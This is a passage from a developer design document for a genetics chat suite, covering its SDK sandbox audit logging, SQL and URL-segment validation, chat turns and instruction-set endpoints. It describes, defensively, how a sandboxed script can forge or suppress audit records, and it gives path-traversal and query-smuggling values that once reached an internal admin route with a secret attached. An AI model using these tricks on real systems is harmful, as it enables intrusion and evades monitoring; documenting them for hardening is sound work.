    one legitimate call (197 bytes after the fix). Sanitising bounds the damage; it does not
    make the values true — only the supervisor stamping them does.
  - **Without a dedicated fd these records are NOT a tamper-evident audit trail, and they say
    so.** In-process the record lands wherever `Executing tool:` lands; in the sandbox the SDK
    runs in a forked child that configures no logging, so a handler is installed on first use.
    Only the `GENETICS_SDK_AUDIT_FD` path is trustworthy: the supervisor holds the write end,
    and the SDK switches off propagation so inherited handlers cannot copy the records back
    onto a shared stream. Every other shape shares a stream with the audited script — the same
    stderr it writes to with `print(..., file=sys.stderr)` — and per-value escaping is
    irrelevant when the writer owns the stream: a forged line parses cleanly through
    `analyze_conversations.py` and can name any user and session. So when no fd is configured
    the SDK emits `SHARED_STREAM_WARNING` once per process on
    `genetics_mcp_server.sdk.audit.meta` (a child logger: it reaches the same sink but must not
    parse or count as a data access), and the analyzer repeats that warning in any report built
    from such a log. Handler installation is keyed on the **pid**, not a one-shot flag, because
    both the module's state and the parent's handlers survive `fork()` — the earlier one-shot
    guard made the fd path unreachable in exactly the shape it exists for. **Nothing sets that
    fd today, and nothing forwards the child's stream to the pod's stdout for the cluster's
    logging agent: the supervisor does not exist yet (`4h6.39`, with the fd and the forwarding
    in `4h6.45`), so every record emitted today is on the untrusted side of this line.**
  - **These records are a best-effort observability signal, not a security control, and no
    in-process change can make them one.** The audited script shares the address space with
    the code that emits them, so every control in `sdk/client.py` is reachable from the code it
    constrains — each of these was demonstrated: forgery by calling
    `logging.getLogger("genetics_mcp_server.sdk.audit").info(...)` directly, or `os.write` to
    the fd number the SDK necessarily leaves in the environment for the child to find;
    suppression of real records via `logger.disabled`, `setLevel`, `addFilter` or
    `removeHandler`; and reset of any budget keyed on a script-writable variable. The bounds
    and sanitisation above make the channel honest and stop it being actively harmful; they do
    not bound what a hostile script can claim, hide or emit. So the trail describes what a
    well-behaved script did, and nothing — a review, an incident write-up, this document —
    may cite it as evidence under an assumption of compromise. The controls that hold against a
    hostile script are outside the process: the sandbox network policy, db-api's own
    `endpoint_access` lines, and the byte/row quotas.
  - **What `genetics-results-suite-4h6.45` owes, stated as a specification** (also in the
    `sdk/client.py` header, so the ticket inherits a design rather than a puzzle):
    1. **The supervisor reads the fd and enforces on the read end.** The child holds only the
       write end; the rate cap, byte cap and per-line length cap are applied by the supervisor
       as it reads, where no code in the child can raise, reset or bypass them, and overrun is
       the supervisor's decision to record and act on.
    2. **The supervisor stamps identity.** `[user=…] [session=…] [execution=…]` must be written
       by the process holding the sandbox token, from its `sub`/`sid`/`jti` claims. The child
       must not be asked to state who it is.
    3. **The child's framing is untrusted input.** The supervisor parses each line, rejects
       what it cannot parse, and re-emits it in its own framing.
  - `scripts/analyze_conversations.py --sdk-log PATH` parses these lines back into per-session
    SDK stats reported **alongside**, never folded into, the tool counts: a tool call is one
    model decision, an SDK call is one line of a script. The source is a log, not
    `chat_history.db` — the calls happen in another process and are never persisted as message
    content — so with no `--sdk-log` the report states the log is absent instead of printing zero.
    It also reads the log-level notices: a shared-stream warning makes the whole SDK section
    say the counts are an upper bound over forgeable lines, truncation records say how many
    executions lost their tail, and refusals are counted separately from data accesses. The
    per-session `sdk_sequence` is bounded to the first 50 calls with the elided count appended
    (a script can make thousands, and the untrimmed join was a ~150 KB cell in every metrics row
    and CSV); the per-function totals in the report come from the exact `sdk_function_counts`
    column instead, which is bounded by the number of SDK functions.
- **Importable standalone.** Nothing under `sdk/` imports the chat backend, the LLM service,
  the MCP server or the SQLite databases, so the package can be installed into a sandbox image
  on its own. `test_sdk.py` asserts this in a subprocess.
- **The import closure is pinned, because the sandbox image ships exactly it.** That image
  installs this distribution and then deletes every `genetics_mcp_server` file outside the
  closure — a prompt-injected script *reads* source, it does not need it to import. The closure
  is ten modules: the package `__init__`; `sdk/{__init__,_runner,client,errors}`;
  `tools/{__init__,chembl,executor,sql_safety,uniprot}`. The analysis modules in
  `sdk/__init__.py`'s `_LAZY_MODULES`, and the `sdk/_mr_estimators.py` that `mr` imports, ship too but sit outside the closure, resolved lazily so
  the servers never import matplotlib or numpy.
  `config/settings.py` was in it until `genetics-results-suite-l41` — it names every internal
  environment variable of the suite — so `uniprot.py` and `chembl.py` import `Settings` under
  `if TYPE_CHECKING` and `ToolExecutor` resolves settings through `_resolve_settings()` at
  first use rather than in `__init__`, falling back to `_PrunedInstallSettings` (a frozen copy
  of the six public-URL/TTL defaults, and an empty `internal_api_secret`, since a sandbox
  holds no secret) when `config.settings` is *itself* not installed — a `ModuleNotFoundError`
  naming anything else in its import chain is re-raised, so a broken install cannot degrade
  into the credential-less fallback, and taking the fallback logs one warning naming no
  variable. `uniprot`, `base_url`, `public_url` and `bigquery_url` are `cached_property` for
  the same reason; `client` is a lock-guarded lazy property rather than a `cached_property`
  because 3.12 dropped that descriptor's lock and the service shares one executor across
  threads, so a race would leak the loser's connection pool past `close()`. Assigning over
  any of them in a test still works.
- **`tools/__init__.py` re-exports `definitions` lazily, and that is load-bearing**
  (`genetics-results-suite-6bv`). `sdk/client.py` imports `tools.executor`, which runs the
  `tools` package `__init__`, so an eager `from genetics_mcp_server.tools.definitions import
  TOOL_DEFINITIONS, ...` there put `definitions.py` in the closure even though `executor.py`
  never imports it. `4h6.70` then added `from pydantic import Field` to `definitions.py` for
  the `minimum`/`maximum`/`pattern` keywords, and the sandbox image — which pins numpy, scipy,
  polars, matplotlib and httpx and nothing else — could no longer `import
  genetics_mcp_server.sdk`. The `definitions` entries of `__all__` — the set
  `_LAZY_FROM_DEFINITIONS` names — now resolve through a module `__getattr__`, so
  `from genetics_mcp_server.tools import TOOL_DEFINITIONS` and `tools.get_anthropic_tools`
  behave exactly as before for chat_api, llm_service, subagent and routers/llm_config, while
  the SDK path never imports the module. Dropping it also stops the sandbox shipping the full
  catalogue of every tool the suite exposes. `ServerToolExecutor` resolves through the same
  hook, from `tools/orchestration.py`, for the same reason. Both sets are listed explicitly
  rather than derived by subtracting from `__all__`: that subtraction routed every name it did
  not recognise to `definitions`, so a name from a third submodule would have raised an
  `AttributeError` naming the wrong file.
- **The endpoint reads must stay behind the settings resolution.** `config/settings.py` calls
  `load_dotenv()` at module scope, so the `GENETICS_API_URL` / `GENETICS_PUBLIC_API_URL` /
  `BIGQUERY_API_URL` reads only see a `.env` file once that module has been imported. They go
  through `_endpoint_env()`, which resolves settings first — reading `os.environ` directly at
  construction would put a standalone run (`scripts/analyze_variants.py`, the SDK outside the
  service) on the hard-coded default URL while still attaching a `.env`-supplied secret to it,
  and would silently disable the BigQuery tools. `test_sdk_import_closure.py` pins this.
- `test_sdk_import_closure.py` measures the closure in a fresh interpreter and asserts
  equality, and then asserts the third-party surface twice over — once at runtime and once
  statically, because neither shape can see the other. At runtime a `sys.meta_path` finder
  makes every module outside the image's surface unavailable **to a shipped file**, and the SDK
  still has to import. Statically, `ast` reads every file the closure ships and refuses any
  import of a top-level name outside the standard library, the sandbox's five pins and the
  package itself, **at any nesting depth** — so a function-level import, one under
  `try`/`except ImportError`, one under `if TYPE_CHECKING` and one inside a module
  `__getattr__` are all caught. The static half is the one that matters here: deferring an
  import is this codebase's house style for adding capability, and a deferred import runs at
  call time, so `import genetics_mcp_server.sdk` proves nothing about it and the
  `ModuleNotFoundError` lands inside a container with no shell and no package manager instead.
  Together they generalise what was a single `dotenv` stub: a per-offender test only ever
  covers the offender already fixed, which is why `l41`'s guard did not catch `6bv`'s pydantic.
- **The guard's verdict is a property of the commit, not of the developer's venv.** The allowed
  module names are written down beside the pins, and the finder allows by that list rather than
  blocking "every other installed distribution". Reading installed metadata instead did three
  things at once: a pin absent locally (scipy) dropped silently out of the allowed set, so its
  dependencies were over-blocked on some machines and not others; `.pth`-installed modules such
  as `_virtualenv` belonged to no distribution and were therefore never blocked at all; and
  every environment marker that did not mention `extra` was ignored, which admitted
  `exceptiongroup` — a requirement `anyio` declares only below Python 3.11 — into a set
  describing a 3.11 image, the one direction in which the guard was ever laxer than the image.
  Nothing walks requirement metadata now, so there are no markers left to evaluate. The finder
  is proved live by driving it from a synthetic frame carrying a shipped file's name, rather
  than by asserting some dev-only distribution is blocked: that older self-check coupled a
  security guard to `dotenv` and `pydantic` being installed, and so failed in a venv built from
  the sandbox's own requirements — the environment closest to the thing under test. What is
  left to the image build is the standard library's own version boundary: names are matched
  against this interpreter's `sys.stdlib_module_names`, and
  `genetics-results-suite/sandbox/build-checks.py` runs the same static scan inside the
  builder, on 3.11, against the modules pip actually resolved.
- Every probe forces `src/` onto the subprocess `PYTHONPATH` and asserts
  `genetics_mcp_server.__file__` resolves under it, so an editable install pointing at another
  checkout cannot make it measure the wrong tree. Widening the closure means widening
  `SDK_ALLOWLIST` in `genetics-results-suite/sandbox/prune_venv.py` in the same change, or the
  image build fails.

### SQL safety at the SDK boundary

Five executor methods have no results-api endpoint and build BigQuery SQL themselves
(`get_asm_qtl_by_gene`, `get_open_chromatin_by_gene`, `get_variant_effect_by_gene`,
`get_mpra_by_gene`, `get_mpra_pip_concordance_by_gene`). The db-api's `/query` endpoint accepts
`{sql, max_rows, dry_run}` — **a SQL string with no parameter-binding channel** — so a value
cannot be bound and must be validated before it is spliced in.

`tools/sql_safety.py` is the single place that happens. It is an allow-list, not escaping:
`quote_literal()` accepts a value only if every character is in `[A-Za-z0-9_.@:/+-]` (≤128
chars), which excludes quotes, the backslash escape, the statement separator, whitespace and
parentheses, so an accepted value cannot terminate the literal it sits in. `normalize_literal()`
returns the same validated value **unquoted**, for the callers that also reuse it outside SQL
(the `"gene": gene` echo field, the `filename=f"{gene}_mpra.tsv"` download name that
`chat_api.py` interpolates into a `Content-Disposition` header) — validation runs on the
stripped value, so the raw argument can still carry CR/LF the allow-list never saw.
`sql_int()` and `sql_float()` coerce through `int()`/`float()` with range checks, so a numeric
slot never receives a string at all, and parenthesise a **negative** token so `g.gstart -
{token}` cannot render `gstart--5` (a line comment) if the f-string's space ever disappears;
positive tokens stay bare because BigQuery's `LIMIT` takes a literal, not an expression.
`_gene_window_cte()` renders the shared gene-span CTE from an already-validated literal.

A rejected value returns the executor's normal `{"success": False, "error": ...}` and the query
is never issued. This is defence in depth over the db-api's own `authorize_query`, which
already rejects anything that is not a plain SELECT over the exposed views.

The same five methods gained a `limit` argument (bounded at 100k) so the SDK can raise the
statement's `LIMIT` without a second code path, and the validated token is coerced back with
`int()` before it reaches `query_database(max_rows=...)` — `sql_int` accepts `500.0`, and a
float `max_rows` makes `all_rows[:max_rows]` raise `TypeError` on any result larger than the
limit, surfacing as the generic internal-error message. `limit` defaults to `MAX_ROWS` in the
SDK rather than 500: **it is a display bound, not a work or transfer bound.** `query_database`
calls `_strip_trailing_limit()` and then fetches `max(max_rows, 100_000)`, so the builders'
trailing `LIMIT` never reaches BigQuery — the join and `ORDER BY` run in full regardless, and a
low `limit` buys nothing but a positional prefix of an ordered result. The stripping serves the
chat tool's download link; `GeneticsClient.sql()` passes `strip_limit=False` so a script's own
`LIMIT` reaches db-api as written — stripped, a `LIMIT 10` over a large view exceeded the
25 000-row sandbox cap and raised as a truncated result.

**Each consumer of these five results gets the shape it can actually use** (`_bq_gene_payload`).
db-api returns rows positionally with the names in a separate `columns` key, and both consumers
used to be handed the bare `rows`:

- `results`, which goes to the **model**, is a list of **dicts** built by zipping `columns` with
  each row. The model was previously shown `[["19", 44908822, 12.3], …]` — values with no names,
  so ASM-QTL, open-chromatin, variant-effect and MPRA by-gene answers were guesswork. This set is
  capped, so building dicts is cheap.
- `_download_data` uses the `{"columns", "rows", "filename"}` form, which `_convert_to_tsv`
  already has a branch for. Passing a list of lists under `results` instead hit that function's
  `results[0].keys()` and raised `AttributeError` inside `_process_download_hints`' `except`, so
  **the download link silently vanished** (that swallowing is fixed — see "Downloadable results"
  below — and the same mistake now raises `DownloadShapeError`). The positional form is also the
  right one here: the download carries up to 100k rows and would be flattened back anyway.

Names always come from `columns` positionally, never from dict iteration order, and a row whose
arity disagrees with `columns` — or that is not a positional sequence at all — makes the tool
return `success: False` rather than label genomic values with the wrong column names. That
validation lives in `_positional_rows`, shared rather than duplicated.

`get_hla_by_allele` is the sixth BigQuery-backed tool and had both defects independently: it
landed in parallel with the fix above, so it shipped bare positional lists to the model and a
dead download link. It now shapes its payload the same way — named dicts in `results`, the
`{columns, rows}` form in `_download_data`, and the same loud failure on a mismatch — through
`_positional_rows`. It keeps its own payload builder rather than calling `_bq_gene_payload`
because it is keyed on `allele`/`resource`/`min_mlogp`/`min_info`/`count`, not on `gene`.

Every one of them returns `total_count` and `truncated` unconditionally (`_query_metadata`): a
capped page that does not say so is indistinguishable from a complete answer, and an MCP client
has no way to ask for the flag. `total_count` is db-api's row count for the statement with its
trailing `LIMIT` stripped, so it is every matching row, not the page. The five by-gene tools
take `limit` on both tool surfaces, which is the argument that lifts the cap; an open-chromatin
locus beyond db-api's own row cap is reached by tiling `get_open_chromatin_by_region`, which
streams from results-api and is not capped.

They also take `with_metadata=False`. When set, the returned dict additionally carries the
underlying query's `columns`, `capped_by_server` and `server_row_cap`. An **empty** result has
no row to carry names, and `_frame()` builds `pl.DataFrame({c: [] for c in columns})` so a script
filtering a no-hit gene gets an empty frame instead of `ColumnNotFound`; the two cap fields are
what `_check_truncation` reads to word its error. These stay opt-in so the model's payload is
not padded with them.

### Empty results keep their schema

A sandboxed script filters whatever frame it gets, so an empty result that has lost its
column names turns an ordinary no-hit query into `ColumnNotFoundError` and costs a retry
iteration (`genetics-results-suite-6uk`). The two backends get there differently:

- **db-api** carries `columns` from the BigQuery job schema, which exists for a zero-row
  result. Covered by `with_metadata=True` above.
- **results-api** returns a bare JSON array, so an empty one is `[]` with no schema at all.
  It now advertises the served file's own header line in an **`X-Columns` response header**
  (one change in that repo's `range_response`, covering all 11 JSON-range routers).
  `ToolExecutor._columns_meta` lifts it into a `column_names` key on the result dict.

`_columns_meta` returns a **dict to splice with `**`** and is gated on
`ToolExecutor(expose_columns=True)`, which only `GeneticsClient` passes: a tool result dict
*is* the MCP tool payload and the chat backend's model input, and this epic freezes both, so
with the flag off — or on an endpoint that does not advertise (`/v1/rsid/variants`; LD is a
different service) — the dict is byte-identical to before. An **injected** executor keeps whatever it was built with, so an empty
results-api result through the running service's shared executor falls back to a bare frame
rather than silently changing that service's tool output.

`column_names` is deliberately **not** merged into db-api's `columns`. db-api's is required
to read positional rows; this one is advisory, because results-api's rows are already named
dicts. `_frame()` consults `column_names` only when the result is empty — routing a
non-empty results-api result through the positional constructor would give up
`pl.from_dicts`' `strict=False` fallback for the mixed-type columns upstream does produce.

The results-api endpoints outside the `range_response` family compute their JSON, so they
have no file header to read and **declare** their columns instead
(`genetics-results-suite-8a1`, in results-api; the declaration is refused there when it
disagrees with a returned row). From this side they are indistinguishable — the same
`X-Columns` header lifted by the same `_columns_meta` — so the executor change was one
splice per call: `search_phenotypes`, `search_genes`, `get_genes_in_region`,
`get_nearest_genes`, `get_gene_group_members`, `get_gene_based_results_by_phenotype`,
`get_credible_set_leads_by_phenotype`, and `get_gene_disease_associations` on **both** its
200 and its 404 branch (that endpoint expresses "no associations" as a 404 this executor
already reads as an empty result). `get_credible_sets_by_phenotype` and
`get_exome_results_by_phenotype` already spliced it and were simply never being sent one.

`get_gene_based_results` is the exception: it requests TSV, so its schema is the header line
`csv.DictReader` has already consumed and `tabix -h` prints even for a locus with no hits.
`_columns_meta_from(reader.fieldnames)` lifts it, gated on the same `expose_columns` flag.

Still not covered, re-derived from results-api's routers rather than assumed:
`lookup_variants_by_rsid` (`/v1/rsid/variants`) and the LD calls, which go to the FinnGen LD
server. `normalize_gene_symbols` is unaffected — the SDK builds that frame with an explicit
`columns=`.

`tests/test_sdk_empty_result_schema.py` used a fake transport that attached `X-Columns` to
every response, which meant it asserted coverage it could not observe: three
`json_phenotype`-backed branches sat in its parametrize as covered while results-api sent
them no header. The transport now advertises only for paths in `_ADVERTISING_PATHS`,
re-derived from that repo, so an endpoint that does not advertise fails this suite.

A named column is still not a typed one. On the db-api half, a column that is NULL in every
row, and every column of a zero-row result, infers as polars `Null`, which fails a boolean
filter, a `.str` call or a join. db-api reports BigQuery's type per column
(`column_types`); the executor forwards it only when `expose_columns` is set, and
`sdk/client.py::_typed` casts the `Null` columns to it. Populated columns keep their
inferred dtype. The results-api half has no type source, so its all-null and empty columns
stay `Null`.

### URL path segments

`sql_safety` guards the six SQL slots; the ~59 other caller-controlled values are interpolated
into **results-api URL paths** on `self.client`, which carries the internal bearer token. httpx
normalises `..`, so an unencoded segment is not a cosmetic problem: `mpra(variant=
"../../admin/users")` resolved to `http://api.internal:2000/api/v1/admin/users` with the secret
attached, and `variant="x?a=b#c"` appended an attacker-controlled query string — defeating the
typed surface entirely. `executor._seg()` (`quote(value, safe="")`, plus explicit encoding of
the bare `.`/`..` segments that `quote` leaves alone because `.` is unreserved) now wraps every
such segment, including the ones passed to `_build_download_url()`.

## Server-owned turns (`turns.py`)

A turn is a task the `TurnRegistry` owns, keyed by `message_id`; `POST /chat/v1/chat` starts it
and returns only its first *subscription*. The response's generator replays the turn's buffered
events from a sequence number and tails it; a client disconnect cancels that subscription and
nothing else. This is what lets a laptop sleep mid-answer without the answer being lost: before
it, the model ran inside the response and the browser was the only writer of chat history.

- **Events** are `(event, payload)` pairs from `chat_api.event_generator`, buffered in memory with
  their sequence number, which travels as the SSE `id`. A subscriber that lost its connection asks
  `GET /chat/v1/chat/turns/{message_id}/events?from_seq=<last id + 1>` for the rest. Owner only —
  the turn's `user` must equal the caller's — and 404 for anyone else and for a turn that has been
  evicted (`RETAIN_SECONDS`, ten minutes after it settled).
- **Stopping** is `POST /chat/v1/chat/turns/{message_id}/cancel`, which cancels the task. The
  `CancelledError` propagates into `stream_chat` exactly as a disconnect used to, so its abandoned-
  turn metrics path is unchanged. The registry then appends a `cancelled` event so a subscriber can
  tell a stopped turn from a lost connection, and finishes normally. Cancel is a no-op once the
  source has closed: cancelling during the write below would lose the row.
- **Persistence** is the finish hook `_turn_persister` builds per request: `render_transcript`
  turns the buffered events into the same `content` string the browser accumulates on screen —
  prose, plus the `[IMAGE:…]`, `[FILE:…]`, `[TOOLUSE:…]` and `[MCPAPP:…]` markers by the grammar of the
  browser's `imageMarker.ts`, `fileMarker.ts` and `toolCallMarker.ts` — and `add_message` writes it
  with `content_json` and `tool_results_json` from the `done` event, in a worker thread. It runs
  for every ending (complete, error, cancelled) that produced any content; a secret chat or a
  turn with no `session_id` has no hook. The browser writes the user message before the request
  and no longer writes the assistant message. The marker grammar exists on both ends because the
  two cannot import one module; `tests/test_turns.py` decodes the Python output with the
  browser's regexes.
- **Two flags, not one.** `closed` ends subscriptions; `settled` is set after the hook. Session
  detail (`GET /chat/v1/chat/sessions/{id}`, owner only) reports `active_turn` while a turn of
  that session is unsettled, so a browser that reloads between the last event and the row landing
  attaches to the turn rather than reading an empty history.
- **Shutdown.** uvicorn's graceful drain counts connections, and a detached turn is not one. The
  lifespan awaits `TurnRegistry.drain(TURN_DRAIN_TIMEOUT_S)` before closing the LLM service, and
  cancels what outlives the deadline. sse-starlette closes open streams at SIGTERM, so connected
  browsers reattach to the new pod; the buffer is per process, so they find their answer in
  history rather than in the buffer.
- **One replica.** The buffer is in-process; chat-backend runs one pod with `strategy: Recreate`
  for reasons stated on its Deployment, so a reconnect has nowhere else to land.

## Response Length

The chat API takes a `verbosity` parameter (`"brief"` — the default — or `"detailed"`), surfaced in the web UI as the **Answer** radio group beside the literature-backend and tool-profile selectors. `chat_api.stream_chat` appends the matching fragment from `_VERBOSITY_PROMPTS` (`config/defaults.py`, via `verbosity_prompt()`) to the end of the system prompt.

| `verbosity` value | Effect on the write-up |
|-------------------|------------------------|
| `"brief"` (default, and the fallback for null/unrecognized values) | Report the three-pass analysis as its conclusions: the answer, the rows that carry it, and interpretation-changing caveats. Retrieved-but-unused data is left to the `INCLUDE_IN_RESPONSE` download links, with a one-line note of what was held back |
| `"detailed"` | The full pass-by-pass write-up — complete data extraction, then literature, then analysis, with the per-source inventory |

**The setting scopes presentation, never method or rigor.** The three-pass approach under "Analyzing data" and every grounding rule apply identically at both settings; only the volume of what gets printed changes. An unrecognized value falls back to `"brief"` rather than raising, since a presentation preference must not fail a chat turn.

Both fragments sit inside the **shared** cached system block (block 0 — see "Instructions" below for the split), so each setting keeps its own prompt-cache entry instead of invalidating the other's. The setting is per-request, and `chat_messages.verbosity` records the value in force per message the same way `literature_backend`, `tool_profile` and `instruction_set_id` do — so reopening a conversation restores the answer detail it was last held under. The column carries the same `ON CONFLICT` full-row-replace semantics as its siblings: a save that omits it clears it.

## Instructions (user-authored system-prompt text)

A user can store several named sets of their own instructions ("I'm a statistician", "answer in
Finnish") and pick one per chat. UI label **Instructions**, code noun `instruction_set`. The
selected set's text is wrapped and appended to the system prompt as a second, separately cached
block. The browser surfaces it in two places (`../genetics-results-browser`): an **Instructions**
entry in the account menu opening `InstructionsDialog.tsx` (list / create / edit / archive /
per-set version history, with clonable example sets), and a compact selector in the chat options
row beside **Answer**.

### Data model (`llm_config.db`)

| Table | Shape |
|---|---|
| `user_instruction_sets` | One row per set — `id` (uuid4), `user_id`, `name`, `body`, `created_at`, `updated_at`, `archived_at`. Index `(user_id, archived_at, updated_at DESC)` |
| `user_instruction_set_history` | Append-only, one row per save — autoincrement `id`, `set_id`, `user_id`, `name`, `body`, `changed_at`, `comment`. Index `(set_id, changed_at DESC)` |

Unlike the tool-description and user-setting tables, which *are* their own history, a set has a
current row plus a separate history table. `archived_at` is a soft delete and **there is no hard
delete**: `chat_messages.instruction_set_id` lives in `chat_history.db`, a different SQLite file
where no foreign key can enforce the reference, so a `DELETE` would silently orphan it.

A one-shot migration in `_migrate_to_history_tables` hands each user their last version of the
retired per-user instructions feature (removed in 99fbdac; `user_instructions_history` is no
longer created for new databases and is deliberately not dropped) as a set named `Imported`,
keeping the original `changed_at` so it does not claim to be the user's newest edit. The guard is
per user — the row is imported only where that user holds *no* sets at all — so one user owning a
set cannot strand everyone else's legacy text, and idempotency survives archiving.

### Caps

| Cap | Value | On write |
|---|---|---|
| `INSTRUCTION_SET_MAX_BODY_CHARS` | 4000 | `InstructionSetBodyTooLong` → **413** |
| `INSTRUCTION_SET_MAX_PER_USER` | 20 | `InstructionSetLimitReached` → **409** |

Both are re-applied on read, because a stored row can predate a cap or survive it being lowered:
`list_instruction_sets` returns at most 20 rows, and `get_instruction_set` returns the full stored
body with `body_over_cap=true` rather than truncating it — the dialog reads that flag to explain
why saving the set back unchanged is rejected (`update` refuses an echoed-back over-cap body)
instead of looking broken. The chat path truncates instead of rejecting; see below.

### Endpoints

All scoped to the authenticated caller (`routers/llm_config.py`); the list below is generated
from the route decorators by `scripts/gen-doc-blocks.py`:

<!-- BEGIN GENERATED: instruction-set-endpoints -->

- `GET /chat/v1/llm-config/user/instruction-sets` (`list_instruction_sets`) — List the current user's non-archived instruction sets, most recently edited first. raises 401.
- `POST /chat/v1/llm-config/user/instruction-sets` (`create_instruction_set`) — Create a new instruction set for the current user. body `{name, body, comment?}`; raises 400, 401, 409, 413.
- `PUT /chat/v1/llm-config/user/instruction-sets/{set_id}` (`update_instruction_set`) — Update one of the current user's instruction sets. body `{name?, body?, comment?}`; raises 400, 401, 404, 413.
- `DELETE /chat/v1/llm-config/user/instruction-sets/{set_id}` (`delete_instruction_set`) — Archive one of the current user's instruction sets. answers **204**; raises 401, 404.
- `GET /chat/v1/llm-config/user/instruction-sets/{set_id}/history` (`get_instruction_set_history`) — Recent versions of one of the current user's instruction sets, newest first. `?limit=20` (1–100); raises 401, 404.

Every route above takes `Depends(auth_required)`. The status codes are the ones the handler raises itself, not those of the helpers it calls.

<!-- END GENERATED: instruction-set-endpoints -->

400 is an empty name or body; 413 and 409 are the two caps above. On the write routes 404 covers
a set that is not the caller's *or* is archived — an archived set is deleted as far as the user is
concerned, so editing one must not report success — while the history route still answers for an
archived set, so history survives a delete.

Cross-session memory is a separate opt-in feature (documented under "Cross-session memory
premise measurement" below), and its endpoints live in `routers/chat_history.py` rather than
`llm_config.py`. They are scoped to a **project**: the project CRUD and per-project session list,
filing a conversation into one, the project's digest rendered fresh, and the pin toggle (generated
by `scripts/gen-doc-blocks.py`):

<!-- BEGIN GENERATED: project-endpoints -->

- `PUT /chat/v1/chat/sessions/{session_id}/pin` (`pin_session`) — Pin a session so it keeps surfacing in the memory digest. Owner only. body `{pinned}`; raises 401, 404.
- `PUT /chat/v1/chat/sessions/{session_id}/project` (`set_session_project`) — File the session into request.project_id, or unfile it with project_id=None. body `{project_id?}`; raises 401, 404.
- `GET /chat/v1/projects` (`list_projects`) — The caller's own projects, most recently active first. raises 401, 404.
- `POST /chat/v1/projects` (`create_project`) — Create a project for the caller. 400 on a blank name or past the per-user cap. body `{name}`; raises 400, 401, 404.
- `PUT /chat/v1/projects/{project_id}` (`update_project`) — Rename the caller's own project. 400 on a blank name, 404 if not theirs. body `{name}`; raises 400, 401, 404.
- `DELETE /chat/v1/projects/{project_id}` (`delete_project`) — Delete the caller's own project. `?with_sessions=false`; raises 401, 404.
- `GET /chat/v1/projects/{project_id}/sessions` (`list_project_sessions`) — The caller's own sessions filed into this project, most recent first. raises 401, 404.
- `GET /chat/v1/projects/{project_id}/memory` (`get_project_memory`) — The caller's memory digest for this project, rendered fresh. raises 401, 404.

Every route above takes `Depends(auth_required)`. The status codes are the ones the handler raises itself, not those of the helpers it calls.

<!-- END GENERATED: project-endpoints -->

`get_project_memory` is answered regardless of the opt-in, so the memory dialog can preview the
digest before the setting is turned on; a pin keeps a conversation in its own project's digest
after it falls out of the in-project window. Like the rest of that router they 404 rather than 403
for something that is not the caller's, and they 404 for a caller that is not an identifiable
person (a service identity, or the shared `anonymous` of an auth-less deployment) — a secret
chat's id 404s at the pin by construction, having never written a row.

`chat_projects` (id, owner, name, timestamps, capped per user by
`chat_history_db.PROJECTS_MAX_PER_USER`) and the nullable `chat_sessions.project_id` carry the
grouping; membership sits on the session, not on its messages, so a fork does not inherit it.
`chat_sessions.context_digest` is **tri-state**: NULL means no digest has been rendered for that
session, a string is replayed verbatim on every later turn, and an empty string records that the
project held nothing else to index — a hit, so the session does not re-render on every turn until
the project gains a second conversation. `set_session_project` nulls it whenever the project
actually changes, which is what makes a move re-render.

`GET /chat/v1/chat/sessions` (`list_sessions`, `routers/chat_history.py`) returns a
`pinned` field per session, sourced from `chat_sessions.pinned_at`.

Status, detail string and response shape are identical for a foreign id and a nonexistent one on
all three id-taking endpoints, so the API leaks no evidence that another user's set exists;
ownership is checked *before* the length cap, so an over-cap body aimed at a foreign id still
404s rather than 413ing.

**Selection reuses the existing user-settings key** `selected_instruction_set`
(`GET`/`PUT`/`DELETE /chat/v1/llm-config/user/settings/{setting_key}`) — there is no separate
selection endpoint. Archiving a set does not clear that pointer; the client drops to *None* and
clears the setting when the stored id no longer lists, mirroring the server's ignore-unknown-id
rule. The other three chat options persist the same way, under `chat_verbosity`,
`chat_literature_backend` and `chat_tool_profile`; the "all" tool profile round-trips through the
literal `all` because the settings `PUT` rejects an empty `setting_value` with a 400. All four keys
hold the user's *default* — the value an explicit control interaction last wrote — while the
`chat_messages` columns hold what each conversation was actually held under, so reopening an old
conversation restores its options without changing what the next new chat starts from.

### Per-turn metrics (`chat_turn_metrics`)

One row per assistant turn that ran, written by `_stream_anthropic`. A turn that finishes is
recorded in the same block that logs the `Chat complete:` line, so the log line and the
`outcome='complete'` row can never disagree; a turn that does not finish is recorded from the
generator's `finally` with its failure kind as `outcome`. **The Anthropic path only** —
`_stream_openai` records nothing, so any aggregate over this table would under-count a
deployment that also served OpenAI. Since `genetics-results-suite-c4s` refuses
`provider="openai"` at the request boundary, no such deployment can exist and the gap is
latent rather than live. Its columns, as a fresh database creates them
(`_TURN_METRICS_COLUMNS` in `db/chat_history_db.py`, generated by `scripts/gen-doc-blocks.py`):

<!-- BEGIN GENERATED: turn-metrics-columns -->

| column | type | constraint |
|---|---|---|
| `id` | TEXT | primary key |
| `session_id` | TEXT | nullable |
| `message_id` | TEXT | nullable |
| `user_id` | TEXT | nullable |
| `iterations` | INTEGER | not null |
| `tool_call_count` | INTEGER | nullable |
| `input_tokens` | INTEGER | not null |
| `output_tokens` | INTEGER | not null |
| `cache_read_tokens` | INTEGER | nullable |
| `cache_create_tokens` | INTEGER | nullable |
| `cost_usd` | REAL | not null |
| `wall_ms` | INTEGER | nullable |
| `tool_profile` | TEXT | nullable |
| `model` | TEXT | nullable |
| `source` | TEXT | not null, default `'live'` |
| `outcome` | TEXT | not null, default `'complete'` |
| `created_at` | TIMESTAMP | nullable, default `CURRENT_TIMESTAMP` |

<!-- END GENERATED: turn-metrics-columns -->

Before it, these numbers existed only in Cloud Logging and had to be recovered from
the BigQuery log sink; `chat_messages.content_json` is not a substitute, because it flattens a
whole turn's blocks into one assistant record, leaving parallel and sequential tool calls
indistinguishable and roundtrips per turn underivable.

- **`source`.** `live` for a turn the stream recorded, `log` for one recovered from the log
  sink, `cache` for the zero-output requests of `prompt_cache.py`: one row per keep-alive run
  (`iterations` is the number of re-sends, the session and user are the conversation's) and one
  per pre-warm (no session, no user). A `cache` row is spend, not a turn — sum it into cost,
  leave it out of anything that counts or averages turns.
- **Refused requests.** `rate_limited` and `too_large` are requests `chat_api` refused (429,
  413) before a turn began: all-zero rows, written because the browser saves the user message
  before it posts, so a refusal otherwise looks like a turn that died. Never for a secret chat.
  The nightly judge is shown them as `[SERVICE NOTICE]` lines and told to judge the
  conversation without the refused message.
- **`outcome` and abandoned turns.** `complete` for a turn that reached `Chat complete:`;
  `error`, `timeout` (the 300 s model-call timeout) or `cancelled` (the client went away, which
  arrives as a cancellation or a `GeneratorExit` at whatever the generator was awaiting) for one
  that did not. An abnormal row holds the figures of the model calls whose usage arrived before
